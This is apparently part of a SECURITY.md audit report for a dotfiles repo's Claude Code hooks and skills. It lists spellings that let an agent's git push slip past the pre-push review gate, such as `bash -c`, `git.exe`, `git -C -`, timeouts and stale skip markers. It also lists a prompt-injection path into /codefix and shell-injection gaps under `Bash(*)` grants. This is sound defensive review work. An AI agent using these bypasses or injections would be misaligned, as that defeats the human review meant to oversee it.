[NOTE] hooks/pre-push-codereview.sh:218-240, 247-277, 282-310, 330-398 — the walker misses a push in
some spellings that are not wrappers (quoted or escaped `git` and `push`, `coproc`, `timeout 1.5m`,
aliases, brace expansion, an escaped operator inside a word), and a statement can run before the
push inside a value the hook steps past.
  Status: found 2026-11-03 at 8e8dee7; last checked 2026-11-07 at d12ce05; carried, not re-checked

[NOTE] hooks/pre-push-codereview.sh:487-525 — two spellings make the hook judge a repo other than
the one git pushes from: a layout whose config sets `core.worktree`, and `git -C - push`, where
`cd -P -- -` goes to $OLDPWD.
  Status: found 2026-10-02 at c03a14c; last checked 2026-11-07 at d12ce05; carried, not re-checked

[NOTE] hooks/pre-push-codereview.sh:94-152, 188-240, 295-310 — the hook's run time grows with the
square of the command's length in a few shapes (a long quoted word it steps over, a long run of
trailing backslashes, many quoted heredoc markers), so a long command can outlast the 30 s timeout
and then runs, since the gate entries set no `onFailure` (accepted risk).
  Status: found 2026-10-13 at 6c9741a; last checked 2026-11-07 at d12ce05; carried, not re-checked

[NOTE] hooks/pre-push-codereview.sh:337, 461 — the walker treats only a token named `git`, or a
path ending in /git, as git, so `git.exe push` (which runs git in Git Bash) passes the gate, and
`gh` has the same gap; listed for a decision.
  Status: found 2026-10-13 at 6c9741a; last checked 2026-11-07 at d12ce05; carried, not re-checked

[NOTE] hooks/pre-push-codereview.sh:845-848 — the skip marker is honored at any age and for any
diff, ahead of push_sends_commits_outside_head, so a marker left by a tag-only or terminal push lets
a later unreviewed agent push through; deferred to BACKLOG.md (skip-marker-bound-to-diff).
  Status: found 2026-10-02 at c03a14c; last checked 2026-11-07 at d12ce05; carried, not re-checked

[NOTE] claude/skills/spec/SKILL.md:8-9 — since 6f43afe made the frontmatter parse, /spec is an
inline, model-invocable skill whose `allowed-tools` grants `Bash(*)`, Write, and Edit for the rest
of the turn that invokes it.
  Status: found 2026-10-02 at c03a14c; last checked 2026-11-07 at 1d1b5da; carried, not re-checked

[NOTE] bin/codereview-marker:131-144 — the security surface keeps agent-instruction markdown only by
a fixed name list, so markdown that agents read as instructions under other names
(claude/references/*.md, a skill's references/, `@`-imported files) counts as plain documentation.
  Status: found 2026-10-02 at c03a14c; last checked 2026-10-13 at 6c9741a; carried, not re-checked

[NOTE] bin/codereview-marker:104-109, 188 — marker_dir ignores mkdir and chmod failures and checks
neither the directory's owner nor whether it is a symlink, and `write` follows a symlinked marker
path; deferred to BACKLOG.md (marker-dir-ownership-check).
  Status: found 2026-10-02 at c03a14c; last checked 2026-10-13 at 6c9741a; carried, not re-checked

[NOTE] bin/codereview-marker:170-178 — the marker hashes only the net diff against the base, so a
secret committed and then deleted inside the pushed range ships in history without review; deferred
to BACKLOG.md (push-gate-net-diff-secret).
  Status: found 2026-10-02 at c03a14c; last checked 2026-10-13 at 6c9741a; carried, not re-checked

[NOTE] claude/skills/pr/SKILL.md:152 — the PR template puts free text derived from commit messages
inside double-quoted shell arguments, where backticks or `$(...)` run as commands under the skill's
`Bash(*)` grant.
  Status: found 2026-10-02 at c03a14c; last checked 2026-11-07 at 1d1b5da; carried, not re-checked
```

No prior finding in the five scanned files is resolved: all 11 are still present and are rewritten
above as they stand. The other 26 NOTEs are carried, since their files are outside this scope. The
full text of the newly condensed one, tests/test-review-external.sh:112-118, is in SECURITY.md at
e648752.

Post-fix re-check of claude/skills/codefix/SKILL.md, claude/skills/codereview/SKILL.md, and
tests/lint-skills.sh: no finding in them is resolved. One of the 26 carried NOTEs,
claude/skills/codefix/SKILL.md:42-45, came into scope. It was re-checked from its full text
(SECURITY.md at c084eac), is still present, and is rewritten above, so 25 stay carried.

### Coverage

All eight dimensions were reviewed for the five files at HEAD 974900b, with a clean working tree.
Read in full: CLAUDE.md, bin/review-external.sh, claude/skills/codereview/SKILL.md,
zat.env-install.sh, and, for context, bin/codereview-marker and claude/skills/codefix/SKILL.md. In
tests/lint-skills.sh, every statement that is not a plain pattern pin was read, and the pins for
the steps these findings cite; the other pins were not read one by one.

- 4415f5c changes bin/review-external.sh, the codereview skill, and zat.env-install.sh by the same
  13 added and 5 removed lines that the last scan re-checked before they were committed.
- Considered, not a finding:
  - Step 4's doc rule lets /codefix edit files outside the diff, CLAUDE.md included, so a change
    that removes a control could get the sentence describing that control rewritten to match. Two
    rules cover this: Step 4 says the code is wrong when it breaks a rule it was meant to keep
    (lines 403-404), and Step 6 holds back a fix that changes policy someone chose (lines
    642-645). Agent-instruction markdown is also in the post-fix re-check, and 974900b's commit
    message records one live run that blocked on a broken CLAUDE.md rule. Both rules depend on the
    model reading a descriptive sentence as a rule.
  - The doc search uses names taken from the diff. The skill grants Grep and gives no shell
    template for the search, and Step 4 already asked for the same kind of search when it traces
    callers.
  - The doc rule leaves out the review-output files, which /codefix may not modify either
    (claude/skills/codefix/SKILL.md:82).
  - The 2026-11-13 scan listed Step 5.6's child here, because Step 3 already runs the same tree's
    tests. It is a NOTE now: a project without tests has no such step, and print mode was confirmed
    to run the tree's hook and MCP server in a folder that had never been trusted.
  - The seven new lint checks run awk, tr, and grep over SKILL.md and README.md. Nothing read from
    those files is evaluated.
- Not verified: a live model's handling of the doc rule, the External-Only range, or the META
  commit; the built-in review's coverage under `--setting-sources user`; Claude Code 2.1.345 on an
  empty settings.json; macOS and Windows; the awk branch of `_calc` (this host has bc).
- Host state checked: ~/.config/claude-reviewers at 0700 and its .env at 0600, only the local
  reviewer configured, `autoMode.classifyAllShell` true, claude.ai skill and plugin sync off, and
  the file modes the settings.json NOTE cites.
- Post-fix re-check, HEAD still 974900b: the three files as /codefix left them, uncommitted (7 lines
  added, 3 removed). All eight dimensions were reviewed for the changed text and for the whole of
  claude/skills/codefix/SKILL.md, which the first pass read only for context. All three files were
  read in full, and the lines that each finding in them cites were checked; their line numbers are
  the working tree's. The probes ran on copies in scratch directories, and no test suite was run.
  Considered, not a finding:
  - With BACKLOG.md on its do-not-modify list, /codefix cannot remove a secret reported there. That
    fails closed: the BLOCK stays open and Step 8 writes no marker. The doc search's new exclusion
    does not narrow the review itself, since a BACKLOG.md edit is still in the review diff.
  - The two new lint checks cannot lose the race in the lint NOTE: one reads the file with no pipe,
    and the other matches text folded to one line, which grep reads whole.
  - README.md is not in the re-check's list (the post-fix NOTE above). Its two edits were read for
    context only: prose on when the review steps run, with no command, URL, package name, or
    credential.

Git history checked for secrets: `git log -p --text --follow -3` for each of the five files, and
`git log -p --text --all --follow` over their full histories (18 to 100 commits each),
pattern-scanned for OpenAI, Anthropic, Google, GitHub, GitLab, AWS, Slack, Hugging Face, npm, and
Tailscale keys, private-key headers, and generic key/token/secret/password assignments, with the
pattern checked against synthetic keys. No hits. None of the five carries a `diff` or `binary`
attribute. PII: the installer template's GitHub URL names `peterzat` (accepted risk below).
Post-fix: the full history of claude/skills/codefix/SKILL.md (4 commits, no such attribute) and the
uncommitted changes to the three files were scanned for the same key types. No hits.

### Accepted Risks

- **`/pr merge` cannot tell reviewed commits from later ones** (claude/skills/pr/SKILL.md, review
  gate conditions 3 and 4): a commit pulled from the PR after the review, or pushed with
  `codereview-skip`, passes the gate. The skill and README state the gap and name a read for pulled
  changes. Deferred 2026-11-07 to BACKLOG `pr-merge-reviewed-changes-hash`.
- **Review files decide review depth** (claude/skills/codereview/SKILL.md, Steps 1, 2, 5, and 6):
  CODEREVIEW.md and SECURITY.md edits inside the reviewed commits can anchor a refresh, mark
  findings accepted, or skip a security scan, and the review diff excludes those files. Needs a
  hostile committer in the reviewed range. Deferred 2026-11-07 to BACKLOG
  `review-files-set-review-depth`.
- **Gate follows `git -C <path>` before approval** (hooks/pre-push-codereview.sh,
  `enter_push_target`): the hook runs `git diff` in the repo a `-C` names before the command is
  approved, so that repo's config (`core.fsmonitor`, `diff.external`) chooses what runs. Accepted
  2026-11-07, following the 2026-11-03 decision to stop patching the tokenizer: the next gate change
  is the heredoc-aware rewrite (BACKLOG `push-gate-quoted-text-false-positive`). If revisited,
  pinning `-c core.fsmonitor= -c diff.external=` on the hook's git calls is the small mitigation.
- **Gate judges only refs spelled on the command line** (hooks/pre-push-codereview.sh): fetched
  refs, refs chosen by config (`remote.<name>.push`, `push.default=matching`), git's abbreviated
  options, `--repo -d`, `--mirror`, and `--recurse-submodules=on-demand` can still send unreviewed
  commits. Accepted 2026-11-07 under the advisory-gate threat model of the detection entry below; a
  git-native pre-push hook, which receives the exact refs, is the structural fix.
- **No `onFailure: block` on the gate entries** (zat.env-install.sh): a hook that times out,
  crashes, or cannot start lets the command through. Accepted 2026-11-07: the hook runs on every
  shell command, so `block` would refuse every shell command while the script is missing, including
  the ones needed to fix it.
- **Submodule `ignore = all` hides pointer changes** (bin/codereview-marker): the marker hash, the
  uncommitted check, the security surface, and the review diff all miss a pointer change in such a
  submodule. Accepted 2026-11-07: zat.env has no submodules, and the setting has to be chosen in the
  repo's own config.
- **Allow list grants general-purpose interpreters** (`zat.env-install.sh:254-296`):
  `Bash(python3 *)`, `Bash(node *)`, `Bash(pip *)`, `Bash(make *)`, and `Bash(git *)` each reach
  arbitrary execution. The deny entries are prefix matches and cannot enumerate every spelling.
  Accepted 2026-08-20 because README.md:225 and the script comment (lines 249-253) state plainly that
  the deny list is a speed bump. `autoMode.classifyAllShell` sends these commands through the
  classifier in auto mode, so the risk as accepted applies to the other permission modes. The Linux
  host has the setting (last verified 2026-12-15), and so did the Windows host (verified
  2026-10-13). The hook's `git diff` before approval (its own entry above) is not covered by this,
  because it runs ahead of the classifier.
- **Venv-activation chains auto-approved outside auto mode** (hooks/allow-venv-source.sh:20-24): in
  default, acceptEdits, plan, and dontAsk modes, the hook returns allow for `. .venv/bin/activate &&
  <anything>`, including pipes, `$(...)`, and further commands. The user kept this behavior on
  2026-10-01 when approving the auto-mode fix, as recorded in CODEREVIEW.md Accepted Risks. The hook
  exists to avoid the eval-like-builtin prompt, and its reach matches the accepted interpreter grants
  in those modes.
- **Third-party model findings reach a code-modifying agent** (`bin/review-external.sh` tagging loops
  at lines 431-437, 534-540, and 597-603): a model steered by attacker-authored code under review can
  emit a correctly tagged finding line that /codefix consumes as a spec. The own-tag demux added in
  379af38 closes the status channel only. It does not limit what a model writes on its own stdout.
- **PII in source files** (hw-bootstrap.sh, LICENSE, NOTICE, README.md, and other references to
  `peterzat`): inherent to a personal dotfiles repo. Reviewed and accepted.
- **Vendor `curl | bash` installers** (hw-bootstrap.sh: NodeSource line 86, Tailscale line 209, Claude
  Code line 217): remote code execution by design over HTTPS to first-party vendor domains, which is
  the documented purpose of a bootstrap script. Not checksum-pinned, consistent with first-party
  supply-chain trust on this box.
- **Predictable `/tmp/cuda-keyring.deb` path** (hw-bootstrap.sh:184-189): `curl -o` to a predictable
  path, then `sudo dpkg -i`. A TOCTOU vector only on a multi-user host; immaterial on the documented
  single-user target. The three service accounts on the Linux host run with PrivateTmp=yes and cannot
  reach it (verified 2026-10-01).
- **Pre-push gate detection is heuristic, not a shell parser** (hooks/pre-push-codereview.sh): the
  walker misses a push inside an interpreter (`bash -c`, `eval`), behind a wrapper that takes a
  non-numeric argument (`sudo -u bob`, `env -u X`, `xargs -a f`, `flock`), or behind a prefix whose
  quoted value holds whitespace (`GIT_SSH_COMMAND="ssh -i key" git push`). Each lets a push bypass the
  advisory codereview gate. Accepted under the advisory-gate threat model. The hook is intentionally
  simple and biased toward over-detection. Since 600d074 the plain `env`, `command`, `xargs`,
  absolute-path, and env-var-prefix spellings this entry used to list are detected, and since 49ecf37
  a `v[0-9]` branch no longer reads as a tag. Re-checked at f564cd4: the interpreter and wrapper
  examples still pass, and a prefix whose quoted value holds whitespace, mixed quotes included, is
  now detected (a prefix holding a substitution with nested quotes is still missed, walker NOTE; and
  after 82379d2, one after a token over 1,024 characters that holds both quote kinds or a
  backslash, or after a comment line that ends in a backslash, regression NOTE). This does not
  cover a recognized push checked against the wrong ref or the wrong repo (the command-line refs
  entry above and the target-repo NOTE), a spelling that is not a wrapper (the walker and regression
  NOTEs), or a recognized push whose hook times out or fails (the tokenizing NOTE and the
  `onFailure` entry above). Whether the Windows spelling `git.exe push` belongs here is open (NOTE
  above).
- **Diff content forwarded to third-party APIs** (`bin/review-external.sh`): when configured, the full
  git diff goes to OpenAI and Google, so any secrets in the diff would be exposed. Sending the diff is
  the script's explicit purpose, and the user opts in by configuring keys. Since 253ad52, /codereview
  Step 5.5 skips the cloud providers when the review reports a secret in the diff (see the markdown
  gap NOTE above); the local provider runs before that check, and its interface requires it to keep
  its input on this machine (bin/review-external.sh:47-49). /codereview external has no such check.

---
*Prior review (2026-12-08, scope: paths, at 6789892, with a post-fix re-check of the fix later
committed as 4415f5c): the six files behind the switch to zat-localreview, `--providers`, and the
local reviewer's start after Step 3; 0 BLOCK / 0 WARN / 37 NOTE, one NOTE (the local reviewer
interface did not require locality) found and fixed in the same run, no secrets.*

<!-- SECURITY_META: {"date":"2026-12-15","commit":"974900b619cc81f1179fb900f6d8695554c95dcc","scope":"paths","scanned_files":["CLAUDE.md","bin/review-external.sh","claude/skills/codefix/SKILL.md","claude/skills/codereview/SKILL.md","tests/lint-skills.sh","zat.env-install.sh"],"block":0,"warn":0,"note":41} -->
